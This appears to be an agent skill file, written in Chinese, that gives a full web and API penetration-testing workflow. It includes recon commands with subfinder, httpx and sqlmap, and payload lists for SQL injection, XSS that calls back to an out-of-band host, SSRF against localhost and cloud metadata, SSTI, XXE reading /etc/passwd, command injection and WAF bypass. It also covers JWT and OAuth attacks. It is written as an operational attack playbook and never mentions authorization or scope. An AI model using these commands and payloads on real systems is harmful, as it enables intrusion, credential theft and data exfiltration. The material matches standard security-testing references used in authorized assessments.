---
name: fusion-web-offense
description: Web/API 渗透测试完整工作流：资产与子域侦察、目录/接口发现、JS 提取、SQLi/XSS/SSRF/SSTI/XXE/文件上传/反序列化/认证与 JWT/OAuth/IDOR/业务逻辑漏洞验证、WAF 绕过与证据记录。包含常用命令、Payload 思路和随包深度模块路由。
---

# Web/API 进攻流程

原则：每个结论必须有请求/响应或时间/回连证据；命中疑似不等于验证成功。先跑通一条最短验证链，再扩展覆盖。

## 1. 目标与信息收集

```bash
subfinder -d TARGET -all -silent > subs.txt
httpx -l subs.txt -sc -title -tech-detect -o alive.txt
katana -list alive.txt -jc -d 3 -o urls.txt
gau TARGET --threads 5 > gau.txt
cat urls.txt gau.txt | sort -u > all_urls.txt
whatweb -a 3 http://TARGET
```

补充：

- 证书透明日志（crt.sh）、DNS（A/AAAA/CNAME/MX/TXT）、端口（nmap/naabu）；
- URL 参数：`arjun -u URL`、`paramspider`、浏览器/爬虫发现；
- JS 接口：下载 bundle → `grep -oE "(/api/|/v[0-9]/|graphql|websocket)[A-Za-z0-9_/?=&.-]*" app.js | sort -u`；sourcemap 还原；
- 登录、注册、重置密码、个人中心、上传、导出、支付、邀请、管理后台、租户边界；
- 认证方式：Cookie、JWT、OAuth/OIDC、SAML、API Key、移动端签名；
- WAF/CDN：响应头、错误页、拦截页、请求头差异、限速；不要在未识别稳定性前高频扫描。

## 2. 漏洞类别与验证命令

### SQL 注入

```bash
sqlmap -u "http://TARGET/ENDPOINT?PARAM=1" --batch --level 3 --risk 2 --random-agent
sqlmap -r request.txt --batch --dbs --technique BEUST
```

手工：

```text
' and 1=1 -- -
' and 1=2 -- -
" and 1=1 -- -
') or ('1'='1
```

- 布尔/时间/报错/UNION/堆叠/二次注入/NoSQL/JSON 注入分别验证；
- 比较响应长度、状态码、正文差异；时间盲注需做 baseline 与重复测量；
- 注入点包括 JSON 字段、Cookie、Header、排序字段、LIMIT/OFFSET、GraphQL 参数；
- 成功证据：数据库名/版本、可控查询结果、可复现请求；不要只贴 sqlmap 的 “vulnerable” 字样。

### XSS

```html
<script>fetch('//OAST/?'+document.domain)</script>
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
javascript:alert(1)
```

- 反射、存储、DOM、盲 XSS 分开；DOM 需看 sink（innerHTML、eval、document.write、location、postMessage）；
- 编码/上下文绕过：HTML 实体、JS Unicode、大小写、双写、模板注入上下文、属性闭合；CSP 需单独分析（nonce/hash/base-uri/unsafe-inline）；
- 存储型 XSS 验证管理员/其他用户触发路径，记录触发页面和存储位置。

### SSRF

```text
url=http://127.0.0.1:PORT/
url=file:///etc/passwd
url=http://169.254.169.254/latest/meta-data/
url=gopher://127.0.0.1:6379/_...
```

- 参数类型：URL、图片地址、webhook、导入、预览、PDF 生成、代理、回调；
- OAST 域名验证出站；盲 SSRF 用 DNS/HTTP 回连；
- 绕过：IP 进制/短域名/重定向/DNS rebinding/URL userinfo/协议白名单差异；
- 云元数据需区分 AWS/GCP/Azure，记录可达路径与实际响应。

### SSTI

```text
{{7*7}}
${7*7}
<%= 7*7 %>
#{7*7}
{{config}}
{{''.class.mro()[1].subclasses()}}
```

- 先确定模板引擎（Jinja2/Twig/Freemarker/Velocity/Handlebars/EJS/Pug/Thymeleaf/ERB）；
- 用无害乘法和错误栈确认，再验证命令执行或文件读取；
- 模板沙箱/黑名单绕过需以目标版本为准。

### XXE

```xml
<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>
```

- 盲 XXE：外部 DTD、参数实体、OAST 回连；
- 入口：XML API、SOAP、SVG、DOCX/XLSX、RSS、配置导入；
- 若回显被过滤，使用错误消息/带外数据验证。

### 文件上传

- 扩展名/ MIME/魔术字节/大小写/双扩展名/`.htaccess`/Web.config；
- 图片马、SVG/XML、ZIP/TAR 解压、导入模板、日志投毒；
- 上传后确认：返回路径、访问权限、是否解析、是否被 WAF/AV 清理；
- 对可执行解析的验证应以实际 HTTP 响应或回连为准。

### 认证、JWT、OAuth、IDOR

- 认证：默认口令、弱口令、限速、MFA/OTP 重放、找回密码 token 可预测、会话固定；
- JWT：`alg:none`、HS/RS 混淆、弱密钥、`kid` 路径/SQLi、`jku/x5u`、JWKS 缓存投毒、过短过期；
- OAuth/OIDC：`redirect_uri` 校验、state/CSRF、PKCE 降级、scope 提升、token 泄露（Referer/日志）；
- IDOR/BOLA：替换对象 ID、租户 ID、用户名、订单号；测试读/写/批量接口；
- 权限提升：普通用户调管理 API、隐藏字段/参数（role、isAdmin、price、discount、ownerId）；
- 业务逻辑：重复提交、竞态、优惠叠加、退款、配额、审批绕过、状态机回退。

### 命令注入/代码执行

```text
; id
| id
$(id)
`id`
&& ping -c 1 OAST_DOMAIN
```

- 入口：参数、文件名、压缩包、导入导出、日志、模板、反序列化、依赖库；
- 盲注用 `sleep`/DNS 回连/写文件到可访问目录；
- RCE 验证需给命令回显或文件落地证据，并记录清理。

### 反序列化/组件漏洞

- Java：`ysoserial`、fastjson/Jackson、Shiro rememberMe、WebLogic/Tomcat、XStream；
- .NET：ViewState、BinaryFormatter、Json.NET TypeNameHandling；
- PHP：`unserialize`、Phar、Guzzle、Laravel；
- Python：pickle、PyYAML；Node：node-serialize、EJS；
- 先确定组件/版本（响应头、JS、pom.xml、错误页），再选对应利用链；不要盲打不匹配的 payload。

### 请求走私/缓存/竞态

- CL.TE、TE.CL、TE.TE，先用时间/差分探针判断前端/后端解析差异；
- 缓存投毒：未键化头（Host、X-Forwarded-Host）、路径规范化差异；
- 竞态：单次/并发余额、优惠券、限额、审批；使用最后字节同步或高并发分组。

## 3. 接口与 GraphQL

- 发现：`/graphql`、`/graphiql`、`/api/graphql`、introspection、`__typename`、schema 文件；
- introspection 关闭时用字段建议/错误信息猜字段；
- GraphQL：批量查询、别名放大、嵌套深度、IDOR（node(id)）、注入（变量类型混淆）；
- API 版本差异：`/v1` vs `/v2`，旧版本鉴权/字段暴露；
- 契约：OpenAPI/Swagger JSON 暴露、Postman collection、mobile API 抓包。

## 4. WAF 与过滤绕过

- 先确认拦截点：参数、Header、正文、频率、IP、Cookie、JS 挑战；
- 编码：URL/双重编码、Unicode、HTML 实体、大小写、注释、分块传输、参数污染（HPP）；
- 内容类型切换：JSON ↔ form ↔ multipart ↔ XML；路径变形：`..;/`、`%2f`、`//`、分号；
- Header：`X-Forwarded-For`、`X-Original-URL`、`X-Rewrite-URL`、Host、Referer；
- 不要只依赖一种 bypass；把每个变体的请求/响应保存下来，确认是真实执行而非只绕过了拦截页。

## 5. 证据与报告

每个漏洞记录：

```text
标题、严重度、URL/参数、前置条件
请求（curl 或原始 HTTP）
响应/回连证据（状态码、长度、关键字段、截图/文件哈希）
复现步骤（编号、账号/角色）
影响（数据/权限/执行）
修复建议（参数化、校验、白名单、最小权限）
```

使用 OAST（interactsh/Burp Collaborator）验证盲打；清理上传文件、测试数据、临时账号；报告里删去真实凭据，保留占位符和哈希。

## 6. 深度模块与工具

- 随包模块：`pentest-tools`、`src-hunter`、`api-security`、`attack-chain`、`code-audit`、`network` 相关。
- 工具与资料：HackTricks、PortSwigger Web Security Academy、PayloadsAllTheThings、OWASP WSTG、SecLists、nmap、ffuf、sqlmap、nuclei、Burp Suite、mitmproxy。
- 遇到流量解密/PCAP：`fusion-packet-capture`；遇到绕过客户端校验/签名：`fusion-reverse-engineering` 或 `js-reverse`。
